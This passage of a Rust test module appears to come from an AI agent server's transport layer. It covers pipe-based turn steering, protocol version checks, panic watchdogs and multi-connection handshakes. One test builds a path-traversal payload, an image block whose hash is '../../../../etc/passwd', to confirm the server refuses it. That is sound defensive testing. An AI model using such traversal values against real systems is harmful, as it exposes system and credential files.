        let mut output = Vec::new();
        serve(&mut reopened, Cursor::new(input.into_bytes()), &mut output).unwrap();
        let messages = parse_output(&output);
        match &response_of(&messages[1]).outcome {
            Outcome::Result(Response::Events { events, .. }) => {
                let approval_decided_at = events
                    .iter()
                    .position(|e| {
                        matches!(
                            &e.body,
                            EventBody::Journal(JournalEvent::ApprovalDecided {
                                decision: ApprovalDecision::Cancelled,
                                ..
                            })
                        )
                    })
                    .unwrap_or_else(|| {
                        panic!("no ApprovalDecided{{Cancelled}} event in {events:?}")
                    });
                let turn_ended_at = events
                    .iter()
                    .position(|e| {
                        matches!(
                            &e.body,
                            EventBody::Journal(JournalEvent::TurnEnded {
                                reason: TurnEndReason::Completed,
                                ..
                            })
                        )
                    })
                    .unwrap_or_else(|| panic!("no TurnEnded{{Completed}} event in {events:?}"));
                assert!(
                    approval_decided_at < turn_ended_at,
                    "the fail-closed decision precedes the turn's own durable close: {events:?}"
                );
            }
            other => panic!("expected Events, got {other:?}"),
        }
    }

    /// A `BufRead` fed lines through a channel, tracking (fully consumed lines, currently
    /// blocked waiting for the next line) behind a `Condvar` — the Task 8 pipe test's way to
    /// prove "the steer line is parsed and in the inbox" (the reader only comes back for
    /// line N+1 after fully processing line N) while keeping the connection OPEN so the turn
    /// can finish and drain the steer. Dropping the line sender is EOF.
    struct ChannelFeed {
        lines: Mutex<mpsc::Receiver<Vec<u8>>>,
        current: Vec<u8>,
        offset: usize,
        state: Arc<FeedState>,
    }

    struct FeedState {
        /// `(lines fully consumed, reader currently blocked waiting for the next line)`.
        state: Mutex<(usize, bool)>,
        cv: Condvar,
    }

    impl FeedState {
        /// Blocks until `n` lines are fully consumed AND the reader is parked waiting for
        /// more — at which point line `n` is guaranteed parsed and sent into the inbox.
        fn wait_quiescent(&self, n: usize) {
            let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
            let mut s = self.state.lock().unwrap();
            while !(s.0 >= n && s.1) {
                let remaining = deadline
                    .checked_duration_since(std::time::Instant::now())
                    .unwrap_or_else(|| {
                        panic!("timed out waiting for the feed to quiesce at {n} lines")
                    });
                let (guard, _timeout) = self.cv.wait_timeout(s, remaining).unwrap();
                s = guard;
            }
        }
    }

    impl std::io::Read for ChannelFeed {
        fn read(&mut self, _buf: &mut [u8]) -> std::io::Result<usize> {
            unreachable!("read_until only calls fill_buf/consume on a manual BufRead impl")
        }
    }

    impl BufRead for ChannelFeed {
        fn fill_buf(&mut self) -> std::io::Result<&[u8]> {
            if self.offset >= self.current.len() {
                {
                    let mut s = self.state.state.lock().unwrap();
                    s.1 = true;
                    self.state.cv.notify_all();
                }
                let next = self.lines.lock().unwrap().recv();
                {
                    let mut s = self.state.state.lock().unwrap();
                    s.1 = false;
                }
                match next {
                    Ok(next_line) => {
                        self.current = next_line;
                        self.offset = 0;
                    }
                    // Line sender dropped: EOF.
                    Err(_) => return Ok(&[]),
                }
            }
            Ok(&self.current[self.offset..])
        }

        fn consume(&mut self, amt: usize) {
            self.offset += amt;
            if self.offset >= self.current.len() && !self.current.is_empty() {
                self.current.clear();
                self.offset = 0;
                let mut s = self.state.state.lock().unwrap();
                s.0 += 1;
                self.state.cv.notify_all();
            }
        }
    }

    /// Task 8, end to end over pipes: `turn/steer` sent while the turn runs — the provider
    /// holds step 0 open until the steer line is provably in the inbox — is enqueued at the
    /// next boundary (`SteeringEnqueued` on the stream BEFORE the `Steered` ack), drains into
    /// the SAME turn's next step as a live-streamed `UserMessage { origin: Steer }`, and the
    /// turn completes normally. **concurrent-turns-plan.md Task 4 (the selector flip):
    /// `TurnSubmitted` now answers at ACCEPTANCE, before any of this — FIRST, not last** (this
    /// test originally pinned "the response last"; concurrent-turns.md §4.3 moved it, shipped
    /// by Task 3, reachable here for the first time now that `serve` threads). "the feed stays
    /// OPEN so nothing disconnects" is also no longer load-bearing the way it once was: a
    /// disconnect no longer aborts a THREADED turn at all (`crate::controls::RoutedInbox::poll`
    /// never synthesizes `ControlEvent::Disconnected` — concurrent-turns.md §4.2.1's own
    /// repair), so closing the feed early would not have cut this turn short either way; kept
    /// open regardless, since every line was already queued before `serve` started and closing
    /// early buys nothing.
    #[test]
    fn mid_turn_steer_end_to_end_over_pipes() {
        let path = crate::store::temp_db_path();
        let state = Arc::new(FeedState {
            state: Mutex::new((0, false)),
            cv: Condvar::new(),
        });
        let state_for_provider = Arc::clone(&state);
        // Quiescent at 4 lines = initialize (Fix 6, round 3B adversarial review 2026-08-28:
        // this `serve` call's own fresh handshake, first through the feed) + subscribe + submit
        // + steer all parsed and in the inbox.
        let gate: Arc<dyn Fn() + Send + Sync> =
            Arc::new(move || state_for_provider.wait_quiescent(4));
        let mut server = gated_controls_server(&path, gate);
        let sink = SharedSink::new();
        let (session, setup_count) = setup_session_over_pipes(&mut server, &sink);

        let (line_tx, line_rx) = mpsc::channel::<Vec<u8>>();
        line_tx.send(initialize_line(1).into_bytes()).unwrap();
        line_tx
            .send(
                line(
                    3,
                    Request::Subscribe {
                        session: session.clone(),
                        from_seq: Seq(0),
                    },
                )
                .into_bytes(),
            )
            .unwrap();
        line_tx
            .send(
                line(
                    4,
                    Request::SubmitTurn {
                        session: session.clone(),
                        content: vec![ContentBlock::text("run curl")],
                        effort: None,
                        skills: vec![],
                    },
                )
                .into_bytes(),
            )
            .unwrap();
        line_tx
            .send(
                line(
                    5,
                    Request::Steer {
                        session: session.clone(),
                        channel: SteerChannel::Steer,
                        drain: DrainMode::OneAtATime,
                        content: vec![ContentBlock::text("also check the tests")],
                    },
                )
                .into_bytes(),
            )
            .unwrap();

        let feed = ChannelFeed {
            lines: Mutex::new(line_rx),
            current: Vec::new(),
            offset: 0,
            state: Arc::clone(&state),
        };

        std::thread::scope(|scope| {
            let sink_for_serve = Arc::clone(&sink);
            let handle =
                scope.spawn(move || serve(&mut server, feed, SharedWriter(sink_for_serve)));
            // Only close the pipe once the whole turn is answered — the steer must drain
            // into a LIVE turn, not be cut short by a disconnect.
            //
            // Routing debug fix (2026-09-20): this USED to wait for `turn_submitted`, which
            // now answers at ACCEPTANCE (concurrent-turns.md §4.3) — essentially immediately,
            // long before the gated provider's own `wait_quiescent(4)` gate even has a chance
            // to resolve. That let `drop(line_tx)` race ahead of the reader thread reaching
            // its own "parked, waiting for a 5th line" state: if the reader's `recv()` for a
            // 5th line found the channel already closed+empty (EOF), it flipped `s.1` back to
            // `false` before `FeedState::wait_quiescent(4)` ever observed it `true`
            // simultaneously with `s.0 >= 4` — a missed-rendezvous that left the gate (and the
            // whole turn) blocked for the full 10 s internal timeout, panicking the turn
            // thread (measured: `timed out waiting for the feed to quiesce at 4 lines`). It
            // also violates this comment's own stated intent once the pipe DOES close before
            // the turn finishes: `local_writer` is torn down eagerly on disconnect (H1's own
            // fix in `Server::handle_inbound`), so every event after that point — including
            // this test's own `TurnEnded` — silently never reaches `sink`
            // (`fan_out_events`'s documented no-op). Waiting for the durable close itself
            // fixes both: the gate has unavoidably already resolved by then, and nothing this
            // test asserts on is lost to a premature disconnect.
            sink.wait_for_substring("\"type\":\"turn_ended\"");
            drop(line_tx);
            handle.join().expect("serve must not panic").unwrap();
        });

        let all = parse_output(&sink.contents());
        let frames = &all[setup_count..];

        let enqueued_at = event_position(frames, "SteeringEnqueued", |e| {
            matches!(
                &e.body,
                EventBody::Journal(JournalEvent::SteeringEnqueued { .. })
            )
        });
        let steered_at = response_position(frames, 5);
        let steered_item = match &response_of(&frames[steered_at]).outcome {
            Outcome::Result(Response::Steered {
                session: s,
                item,
                channel,
            }) => {
                assert_eq!(*s, session);
                assert_eq!(*channel, SteerChannel::Steer);
                item.clone()
            }
            other => panic!("expected Steered, got {other:?}"),
        };
        let enqueued_item = frames
            .iter()
            .find_map(|m| match m {
                ServerMessage::Notification(n) => match &n.notification {
                    Notification::Event { event, .. } => match &event.body {
                        EventBody::Journal(JournalEvent::SteeringEnqueued { item, .. }) => {
                            Some(item.clone())
                        }
                        _ => None,
                    },
                    _ => None,
                },
                _ => None,
            })
            .expect("SteeringEnqueued streamed");
        assert_eq!(steered_item, enqueued_item, "the ack names the minted item");

        let steer_msg_at = event_position(frames, "UserMessage{Steer}", |e| {
            matches!(
                &e.body,
                EventBody::Surface(SurfaceEvent::UserMessage(um))
                    if um.origin == UserOrigin::Steer
            )
        });
        let turn_ended_at = event_position(frames, "TurnEnded{Completed}", |e| {
            matches!(
                &e.body,
                EventBody::Journal(JournalEvent::TurnEnded {
                    reason: TurnEndReason::Completed,
                    ..
                })
            )
        });
        let submitted_at = response_position(frames, 4);
        // concurrent-turns-plan.md Task 6: no `reason` here any more at all
        // (concurrent-turns.md §2.2, §8.1) — this response was written long before the turn
        // actually reached its real end state anyway (see this test's own doc, below, for the
        // timing).
        match &response_of(&frames[submitted_at]).outcome {
            Outcome::Result(Response::TurnSubmitted { .. }) => {}
            other => panic!("expected TurnSubmitted, got {other:?}"),
        }

        assert!(
            enqueued_at < steered_at,
            "durability precedes the ack: {frames:?}"
        );
        assert!(
            steered_at < steer_msg_at,
            "the drained message follows the ack: {frames:?}"
        );
        assert!(
            steer_msg_at < turn_ended_at,
            "the steer drained into the SAME turn, live: {frames:?}"
        );
        // concurrent-turns-plan.md Task 4 (the selector flip): `turn/submit`'s response moves
        // to ACCEPTANCE (concurrent-turns.md §4.3, shipped by Task 3, reachable here for the
        // first time now that `serve` threads) — it answers FIRST, before the turn thread has
        // even called `AgentIngredients::build`, let alone enqueued a steer or ended. This
        // test's own top-of-function doc ("the turn completes normally with the response
        // last") is amended by this same edit: the response is now first, not last.
        assert!(
            submitted_at < enqueued_at,
            "§4.3: response first (acceptance)"
        );
    }

    /// Task 1b test 3: the version probe precedes the known-method lookup — a line that is
    /// simultaneously bad-version AND unknown-method answers `-32600`, not `-32601`. A line
    /// that isn't even JSON-RPC 2.0 is rejected before this build ever asks what it wanted.
    #[test]
    fn version_probe_precedes_method_lookup() {
        let mut server = test_server();
        let mut input = String::new();
        input.push_str("{\"jsonrpc\":\"1.0\",\"method\":\"nope\"}\n");

        let mut output = Vec::new();
        serve(&mut server, Cursor::new(input.into_bytes()), &mut output).unwrap();

        let messages = parse_output(&output);
        assert_eq!(messages.len(), 1);
        match &response_of(&messages[0]).outcome {
            Outcome::Error(e) => {
                assert_eq!(e.code, hephaestus_protocol::codes::INVALID_REQUEST);
                assert_ne!(
                    e.code,
                    hephaestus_protocol::codes::METHOD_NOT_FOUND,
                    "the version probe must run before the known-method check"
                );
            }
            other => panic!("expected an invalid-request error, got {other:?}"),
        }
    }

    // ---- Fix 1 (CRITICAL, adversarial review 2026-08-25): the inbound `ContentBlock::Image`
    // gate, proven against the REAL `serve` topology ----

    /// The EXACT hostile line the review used to prove the hole:
    /// `{"type":"image","hash":"../../../../etc/passwd","mime":"text/html","width":0,
    /// "height":0}` inside a `turn/submit`'s `content`. At `c0b47ae` (before
    /// `ContentBlock::Image` existed at all) this line was refused with `unknown variant
    /// 'image', expected 'text' or 'thinking'`; once the variant landed and before this fix, it
    /// deserialized cleanly and reached `Agent::run_turn`, unvalidated, ungated, into an
    /// append-only log. Hand-assembled JSON (not built through `Request`/`ContentBlock` and
    /// serialized back out) so this test exercises the same raw-wire path a hostile client
    /// actually uses — the only programmatic part is splicing in the session id
    /// `session/create` minted. Proved two ways: the response is a refusal, and a follow-up
    /// `log/events` over the SAME real connection — the wire-level equivalent of
    /// `dispatch::tests::turn_submit_carrying_an_image_is_refused_and_appends_nothing`'s
    /// reload-from-disk — finds no image anywhere in the log and no turn ever started.
    ///
    /// Task 15 deleted the `BLOBS_SERVED` stopgap: `Capability::Blobs` now exists and is
    /// served in both real splits, so `test_server()`'s default `v1_without_loop()` would no
    /// longer refuse this on its own — that IS the intended end state (a client that skips
    /// `blob/put` and hand-crafts `ContentBlock::Image` is trusted the same way every other
    /// client-supplied field is). This test uses `Server::set_capabilities` (a test seam) to
    /// hand-remove `Blobs` after setup, so it keeps proving the gate exists for a build that
    /// genuinely does not serve it — mirroring
    /// `dispatch::tests::turn_submit_carrying_an_image_is_refused_and_appends_nothing`'s own fix.
    #[test]
    fn the_hostile_image_wire_line_is_refused_by_real_serve_and_appends_nothing() {
        let mut server = test_server();
        let mut setup_input = String::new();
        setup_input.push_str(&initialize_line(1));
        setup_input.push_str(&create_session_line(2));
        let mut setup_output = Vec::new();
        serve(
            &mut server,
            Cursor::new(setup_input.into_bytes()),
            &mut setup_output,
        )
        .unwrap();
        let session = match &response_of(&parse_output(&setup_output)[1]).outcome {
            Outcome::Result(Response::SessionCreated { summary }) => summary.id.clone(),
            other => panic!("expected SessionCreated, got {other:?}"),
        };

        // `Capabilities::v1_without_loop()` here is just a convenient hand-built base to strip
        // `Blobs` from (`Server` has no capabilities getter to start from the real default
        // instead) — since server-collapse-plan.md Task 2 it is no longer what `test_server()`
        // itself defaults to (that is `v1_with_controls()` now, for every constructor), but
        // this test's own assertions never touch `Steering`/`Approvals`, so which base split
        // this starts from does not matter to what it proves.
        let mut capabilities_without_blobs = Capabilities::v1_without_loop();
        capabilities_without_blobs
            .served
            .retain(|c| *c != Capability::Blobs);
        capabilities_without_blobs
            .not_yet_served
            .push(Capability::Blobs);
        server.set_capabilities(capabilities_without_blobs);

        let hostile_line = format!(
            "{}\n",
            serde_json::json!({
                "jsonrpc": "2.0",
                "id": 3,
                "method": "turn/submit",
                "params": {
                    "session": serde_json::to_value(&session).unwrap(),
                    "content": [
                        {
                            "type": "image",
                            "hash": "../../../../etc/passwd",
                            "mime": "text/html",
                            "width": 0,
                            "height": 0
                        }
                    ]
                }
            })
        );

        // Fix 6 (round 3B adversarial review 2026-08-28): this `serve` call is a fresh logical
        // connection, so it opens with its own `initialize` — hence 2 messages below, not 1.
        let mut submit_input = initialize_line(1);
        submit_input.push_str(&hostile_line);
        let mut submit_output = Vec::new();
        serve(
            &mut server,
            Cursor::new(submit_input.into_bytes()),
            &mut submit_output,
        )
        .unwrap();
        let submit_messages = parse_output(&submit_output);
        assert_eq!(submit_messages.len(), 2, "{submit_messages:?}");
        match &response_of(&submit_messages[0]).outcome {
            Outcome::Result(Response::Initialized { .. }) => {}
            other => panic!("expected Initialized, got {other:?}"),
        }
        match &response_of(&submit_messages[1]).outcome {
            Outcome::Error(e) => {
                assert_eq!(e.code, hephaestus_protocol::codes::INVALID_REQUEST);
                match &e.data {
                    Some(hephaestus_protocol::ErrorData::BadFrame { .. }) => {}
                    other => panic!("expected a BadFrame refusal, got {other:?}"),
                }
            }
            Outcome::Result(r) => {
                panic!("the hostile image line must be REFUSED, not accepted: got {r:?}")
            }
        }

        // Confirm nothing reached the events table: page the whole log back over the same real
        // `serve` topology (a third fresh connection, same reason as above — Fix 6). `session/
        // create` itself appends two events (a journal `SessionStarted` at Seq(0), then the
        // real `Preamble` at Seq(1) — Task 10) — this asserts against THAT baseline
        // structurally (no image, no turn) rather than an exact count, the same robust pattern
        // `dispatch::tests:: turn_submit_carrying_an_image_is_refused_and_appends_nothing` uses.
        let mut events_input = initialize_line(1);
        events_input.push_str(&line(
            4,
            Request::GetEvents {
                session,
                from_seq: Seq(0),
                limit: 100,
                kinds: None,
            },
        ));
        let mut events_output = Vec::new();
        serve(
            &mut server,
            Cursor::new(events_input.into_bytes()),
            &mut events_output,
        )
        .unwrap();
        match &response_of(&parse_output(&events_output)[0]).outcome {
            Outcome::Result(Response::Initialized { .. }) => {}
            other => panic!("expected Initialized, got {other:?}"),
        }
        match &response_of(&parse_output(&events_output)[1]).outcome {
            Outcome::Result(Response::Events { events, .. }) => {
                assert!(
                    !events
                        .iter()
                        .any(|e| crate::dispatch::event_body_has_image(&e.body)),
                    "no persisted event may carry a ContentBlock::Image: {events:?}"
                );
                assert!(
                    !events.iter().any(|e| matches!(
                        &e.body,
                        EventBody::Journal(hephaestus_events::JournalEvent::TurnStarted { .. })
                    )),
                    "no turn may have started at all — the gate must refuse before \
                     dispatch_submit_turn runs: {events:?}"
                );
            }
            other => panic!("expected Events, got {other:?}"),
        }
    }

    /// The control the review asked for: a text-only `turn/submit`, over the same real `serve`
    /// topology, is completely unaffected by the image gate — run through `EchoIngredients` so
    /// the turn actually executes to completion rather than merely being un-refused.
    #[test]
    fn a_text_only_turn_submit_over_real_serve_is_unaffected_by_the_image_gate() {
        let mut server = Server::with_ingredients(
            SessionStore::open(Path::new(":memory:"), Box::new(FixedClock::new(1_000))).unwrap(),
            Box::new(crate::dispatch::EchoIngredients),
            Box::new(hephaestus_core::FixedClock::new(0)),
        );

        // A REAL cwd, not `create_session_line`'s `/repo`: `Agent::new` (core spec, Task 10)
        // resolves a sandbox root from `cwd` and fails `Storage`/`RootUnresolvable` on a path
        // that does not exist on disk — every turn-execution test needs one, the same
        // requirement `dispatch::tests::expect_session_created_with_real_cwd` documents.
        let mut input = String::new();
        input.push_str(&initialize_line(1));
        input.push_str(&line(
            2,
            Request::CreateSession {
                cwd: std::env::temp_dir().to_string_lossy().into_owned(),
                model: "claude".to_string(),
                parent: None,
                forked_from: None,
            },
        ));
        let mut output = Vec::new();
        serve(&mut server, Cursor::new(input.into_bytes()), &mut output).unwrap();
        let session = match &response_of(&parse_output(&output)[1]).outcome {
            Outcome::Result(Response::SessionCreated { summary }) => summary.id.clone(),
            other => panic!("expected SessionCreated, got {other:?}"),
        };

        // Fix 6 (round 3B adversarial review 2026-08-28): this `serve` call is a fresh logical
        // connection, so it opens with its own `initialize` — `messages.last()` below still
        // finds `TurnSubmitted` regardless, since it stays the LAST frame either way.
        let mut submit_input = initialize_line(1);
        submit_input.push_str(&line(
            3,
            Request::SubmitTurn {
                session,
                content: vec![ContentBlock::text("hello")],
                effort: None,
                skills: vec![],
            },
        ));
        // A real `std::io::pipe()`, not `Cursor` (server-collapse-plan.md Task 2's own
        // consequence): every `Server` now runs a live boundary poll from the FIRST
        // iteration of every turn — before `EchoIngredients`'s provider is ever called — so
        // a `Cursor`'s instant EOF races that very first poll and can abort the turn before
        // it starts (`ControlEvent::Disconnected`, `core::turn`'s own doc: "the one place
        // control input enters the loop — at the top of each iteration"). The pipe's write
        // end stays open — no EOF for the reader thread to observe — until the turn has
        // actually finished, witnessed on the wire by `TurnSubmitted` landing in the sink.
        let sink = SharedSink::new();
        let (reader, mut writer_end) = std::io::pipe().expect("open a pipe");
        let sink_for_writer = Arc::clone(&sink);
        let writer_thread = std::thread::spawn(move || {
            writer_end
                .write_all(submit_input.as_bytes())
                .expect("write the submit-turn input");
            sink_for_writer.wait_for_substring("\"type\":\"turn_submitted\"");
            // `writer_end` drops here, at the end of the closure — the real EOF signal,
            // sent only once the turn is already known complete.
        });
        serve(
            &mut server,
            std::io::BufReader::new(reader),
            SharedWriter(Arc::clone(&sink)),
        )
        .unwrap();
        writer_thread
            .join()
            .expect("the writer thread must not panic");
        let messages = parse_output(&sink.contents());
        let last = messages.last().expect("at least the final response");
        match &response_of(last).outcome {
            Outcome::Result(Response::TurnSubmitted { .. }) => {}
            other => panic!("expected TurnSubmitted, got {other:?}"),
        }
    }

    // ---- Fix 3 (adversarial review 2026-08-25): a panicking dispatch must not hang `serve` ----

    /// `AgentIngredients::build` panics unconditionally. Fix 3's watchdog probe needs a
    /// genuine dispatch-thread panic, deliberately independent of Fix 4 (which closes the
    /// SPECIFIC panics this same review found — using one of those here would prove nothing
    /// once Fix 4 lands, since it would simply stop panicking): this proves the GENERAL
    /// "teardown must run on the unwind path too" property, not one now-closed hole.
    /// `turn/submit` -> `Server::dispatch_submit_turn` -> `self.ingredients.build(..)` is a
    /// normal, always-reachable, public code path.
    struct PanickingIngredients;

    impl crate::dispatch::AgentIngredients for PanickingIngredients {
        fn build(
            &self,
            _cwd: &Path,
            _model: &str,
        ) -> Result<
            (
                Vec<Box<dyn hephaestus_core::Provider>>,
                Vec<Box<dyn hephaestus_core::Tool>>,
                Box<dyn hephaestus_core::Policy>,
                Box<dyn hephaestus_core::Approver>,
                hephaestus_core::SessionConfig,
            ),
            String,
        > {
            panic!(
                "PanickingIngredients::build: deliberate dispatch-thread panic (Fix 3 probe, \
                 adversarial review 2026-08-25)"
            )
        }

        fn roster(&self) -> Vec<hephaestus_protocol::ModelProfileView> {
            vec![]
        }

        /// ctx-window-plan.md Task 2 forced this override: the trait's default
        /// `context_window` reuses `build`, which this double panics on UNCONDITIONALLY
        /// (that panic is the whole point of this fixture — Fix 3's probe). Without this
        /// override, `finish_create_session`'s own `session/create` setup call (this test's
        /// `create_session_line`, which must succeed BEFORE the deliberate panic under test)
        /// would panic immediately at enrichment time instead of at the later `turn/submit`
        /// this test is actually watchdogging — a discovered cost of the default body's own
        /// doc ("cheap, not free"), not a design change to Fix 3 itself.
        fn context_window(&self, _cwd: &Path, _model: &str) -> Option<u32> {
            None
        }
    }

    /// Fix 3. See `TeardownOnDrop`'s own doc for the mechanism; this is the end-to-end
    /// proof. A WATCHDOG, not a plain assertion on `serve`'s return value — the failure mode
    /// under test is "never returns at all", and an assertion never runs if the call it is
    /// asserting on never comes back. Measured before this fix, with this exact rig: `serve`
    /// never settled inside a 5-second watchdog.
    ///
    /// **Re-ignored by concurrent-turns-plan.md Task 4's own selector flip, per Task 3c's own
    /// coverage table** (`docs/plans/concurrent-turns-plan.md`, the row naming this test):
    /// `PanickingIngredients::build` now runs INSIDE `Server::spawn_turn_thread`'s own
    /// `catch_unwind` (concurrent-turns.md §3.1: "a turn thread panicking is observed as
    /// `TurnFinished { outcome: Panicked }`... rather than a poisoned server") — the panic
    /// this fixture exists to trigger never reaches the DISPATCH thread at all any more, so
    /// `TeardownOnDrop`'s own dispatch-side panic-recovery mechanism, which this test's whole
    /// point was to exercise, is never reached: `serve` simply never panics against this
    /// fixture now, watchdog or not. Task 3c's table named this precisely: "needs a fresh
    /// dispatch-thread-panic trigger; not Task 4's" — no such trigger exists yet in this crate
    /// (every dispatch-side `&mut self` method this task touched stays as panic-free as it
    /// was), so this is left `#[ignore]`d rather than guessed at.
    #[test]
    #[ignore = "concurrent-turns-plan.md Task 3c's coverage table: needs a fresh dispatch-\
                thread-panic trigger (PanickingIngredients::build now panics on the TURN \
                thread's own catch_unwind, never reaching dispatch) — not Task 4's own scope"]
    fn a_panicking_dispatch_lets_serve_return_rather_than_hang() {
        let mut server = Server::with_ingredients(
            SessionStore::open(Path::new(":memory:"), Box::new(FixedClock::new(1_000))).unwrap(),
            Box::new(PanickingIngredients),
            Box::new(hephaestus_core::FixedClock::new(0)),
        );

        // A real session, set up over the ordinary (non-panicking) path first: `turn/submit`
        // needs one to look up before `dispatch_submit_turn` ever reaches
        // `self.ingredients.build(..)`, where `PanickingIngredients` detonates.
        let mut setup_input = String::new();
        setup_input.push_str(&initialize_line(1));
        setup_input.push_str(&create_session_line(2));
        let mut setup_output = Vec::new();
        serve(
            &mut server,
            Cursor::new(setup_input.into_bytes()),
            &mut setup_output,
        )
        .unwrap();
        let session = match &response_of(&parse_output(&setup_output)[1]).outcome {
            Outcome::Result(Response::SessionCreated { summary }) => summary.id.clone(),
            other => panic!("expected SessionCreated, got {other:?}"),
        };

        // Fix 6 (round 3B adversarial review 2026-08-28): this THIRD `serve` call is a fresh
        // logical connection too, so `SubmitTurn` needs its own `initialize` ahead of it to
        // ever reach `dispatch_submit_turn` at all — without one it would be refused
        // `NotInitialized` before `PanickingIngredients::build` ever ran, and this test would
        // stop exercising Fix 3 (the panic-unwind teardown) entirely.
        let mut submit_line = initialize_line(1);
        submit_line.push_str(&line(
            3,
            Request::SubmitTurn {
                session,
                content: vec![ContentBlock::text("hi")],
                effort: None,
                skills: vec![],
            },
        ));

        // The watchdog: `serve` runs on ITS OWN thread (it is about to panic inside dispatch),
        // wrapped in `catch_unwind` so that thread reports back over a channel instead of
        // itself panicking. The MAIN thread's bounded `recv_timeout` is the actual assertion
        // under test: before Fix 3, nothing ever arrived here — the writer thread stayed
        // parked forever on `frame_rx.recv()`, and `std::thread::scope` blocked joining it — so
        // a plain, un-timed `handle.join()` would have hung the TEST SUITE ITSELF rather than
        // failing this one test. A bounded channel wait is the only way to turn "hangs forever"
        // into an ordinary, loud test failure.
        let (settled_tx, settled_rx) = mpsc::channel();
        std::thread::spawn(move || {
            let mut server = server;
            let outcome = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
                let mut output = Vec::new();
                serve(
                    &mut server,
                    Cursor::new(submit_line.into_bytes()),
                    &mut output,
                )
            }));
            // `send`'s only failure mode is the receiver already having given up, which only
            // happens after the watchdog below already timed out and failed the test.
            let _ = settled_tx.send(outcome.is_err());
        });

        let panicked = settled_rx
            .recv_timeout(std::time::Duration::from_secs(5))
            .unwrap_or_else(|_| {
                panic!(
                    "serve did not return within 5s of a dispatch-thread panic — Fix 3's \
                     teardown-on-unwind regressed: TeardownOnDrop is not running (or was \
                     removed), a cloned writer Sender is outliving the panic, and the writer \
                     thread's recv() is parked forever"
                )
            });
        assert!(
            panicked,
            "PanickingIngredients::build must actually panic, or this test is not exercising \
             Fix 3 at all"
        );
    }

    // ---- docs/plans/protocol-amendments-gui-plan.md Task 4: the multi-connection transport
    // seam ----
    //
    // The plan names five tests. Four are below, each named for the plan's own words:
    // `two_pipe_pairs_against_one_server_both_handshake_and_both_subscribe`,
    // `an_append_fans_out_to_every_subscribed_connection_in_connection_id_order`,
    // `one_connection_closing_leaves_the_other_serving`,
    // `a_connection_whose_writer_is_gone_is_evicted_on_the_first_failed_send`. The fifth,
    // `serve_stdio_behaviour_is_unchanged`, is deliberately NOT a fifth function here:
    // `serve_stdio` (below) is a four-line wrapper with no logic of its own — it calls `serve`
    // with `Stdin`/`Stdout` in place of a test double, and `serve` is generic over `R: BufRead
    // + Send, W: Write + Send`, so nothing about `serve`'s behaviour can depend on which
    // concrete reader/writer it was handed. The claim the plan wants pinned — "every existing
    // `transport.rs` test passes unmodified" — is exactly what every OTHER test in this module
    // already proves by continuing to pass with no edits to its body (Global Constraint 11);
    // adding a same-named function that re-drives `serve` over another pipe pair would prove
    // nothing beyond what `round_trips_a_session_over_pipes` and `eof_ends_the_loop_cleanly`
    // already do, and would be a tautology dressed as a fifth test rather than a fifth fact.

    /// One simulated client for the Task 4 rig: the test's own end of a real
    /// `std::io::pipe()` (write lines here to feed the server) and the `SharedSink`/
    /// `SharedWriter` double every other test in this module already uses for the OUTPUT
    /// direction (Constraint 21's no-sleep synchronization) — a second real pipe for output
    /// would buy this rig nothing that double does not already give it.
    struct RigConnection {
        input: std::io::PipeWriter,
        sink: Arc<SharedSink>,
    }

    impl RigConnection {
        fn send(&mut self, line: &str) {
            self.input.write_all(line.as_bytes()).expect("pipe write");
        }

        fn frames(&self) -> Vec<ServerMessage> {
            parse_output(&self.sink.contents())
        }
    }

    /// Spawns one connection — a real OS pipe for input, a `SharedWriter` for output — onto
    /// `scope`, tagged `id`, cloning `inbound_tx` for it. This is the rig every later Part I
    /// task's tests build on (the plan's own words for test 1, below): `spawn_connection` over
    /// a real pipe pair, exactly the shape `serve` itself uses, just with the caller choosing
    /// `id` and driving several of them against one `dispatch_loop`.
    fn spawn_rig_connection<'s>(
        scope: &'s std::thread::Scope<'s, '_>,
        inbound_tx: &mpsc::Sender<Inbound>,
        pending: &AtomicUsize,
        id: ConnectionId,
    ) -> RigConnection {
        let (reader, writer) = std::io::pipe().expect("open a pipe");
        let sink = SharedSink::new();
        spawn_connection(
            scope,
            id,
            inbound_tx.clone(),
            pending,
            std::io::BufReader::new(reader),
            SharedWriter(Arc::clone(&sink)),
            None,
        );
        RigConnection {
            input: writer,
            sink,
        }
    }

    /// Test 1 (plan Task 4's own words: "this rig is what every later Part I test builds on;
    /// write it well"): two real `std::io::pipe()`-backed connections against ONE `Server`, in
    /// ONE `std::thread::scope`, `spawn_connection` twice and `dispatch_loop` once — both
    /// handshake independently and both subscribe, proving the whole seam
    /// (`Server::inbound_sender`, `spawn_connection`, `dispatch_loop`) works over real OS
    /// pipes on real threads, not just in-process closures.
    #[test]
    fn two_pipe_pairs_against_one_server_both_handshake_and_both_subscribe() {
        let mut server = test_server();
        let pending = AtomicUsize::new(0);
        std::thread::scope(|scope| {
            let inbound_tx = server.inbound_sender();
            let mut a =
                spawn_rig_connection(scope, &inbound_tx, &pending, ConnectionId::FIRST_REMOTE);
            let mut b = spawn_rig_connection(
                scope,
                &inbound_tx,
                &pending,
                ConnectionId(ConnectionId::FIRST_REMOTE.0 + 1),
            );
            let dispatch = scope.spawn(move || dispatch_loop(&mut server, &pending));

            a.send(&initialize_line(1));
            a.send(&create_session_line(2));
            a.sink.wait_for_flushes(2);
            let session = match &response_of(&a.frames()[1]).outcome {
                Outcome::Result(Response::SessionCreated { summary }) => summary.id.clone(),
                other => panic!("expected SessionCreated, got {other:?}"),
            };

            // `from_seq: Seq(2)` — `session/create` always appends exactly two events
            // (`SessionStarted`, then the real `Preamble`), so subscribing from here replays
            // no history; this test is about handshake-and-subscribe, not replay.
            a.send(&line(
                3,
                Request::Subscribe {
                    session: session.clone(),
                    from_seq: Seq(2),
                },
            ));
            a.sink.wait_for_flushes(3);
            match &response_of(&a.frames()[2]).outcome {
                Outcome::Result(Response::Subscribed { .. }) => {}
                other => panic!("connection a: expected Subscribed, got {other:?}"),
            }

            b.send(&initialize_line(1));
            b.send(&line(
                2,
                Request::Subscribe {
                    session: session.clone(),
                    from_seq: Seq(2),
                },
            ));
            b.sink.wait_for_flushes(2);
            let b_frames = b.frames();
            match &response_of(&b_frames[0]).outcome {
                Outcome::Result(Response::Initialized { .. }) => {}
                other => panic!("connection b: expected Initialized, got {other:?}"),
            }
            match &response_of(&b_frames[1]).outcome {
                Outcome::Result(Response::Subscribed { .. }) => {}
                other => panic!("connection b: expected Subscribed, got {other:?}"),
            }

            drop(a.input);
            drop(b.input);
            dispatch
                .join()
                .expect("dispatch_loop must not panic")
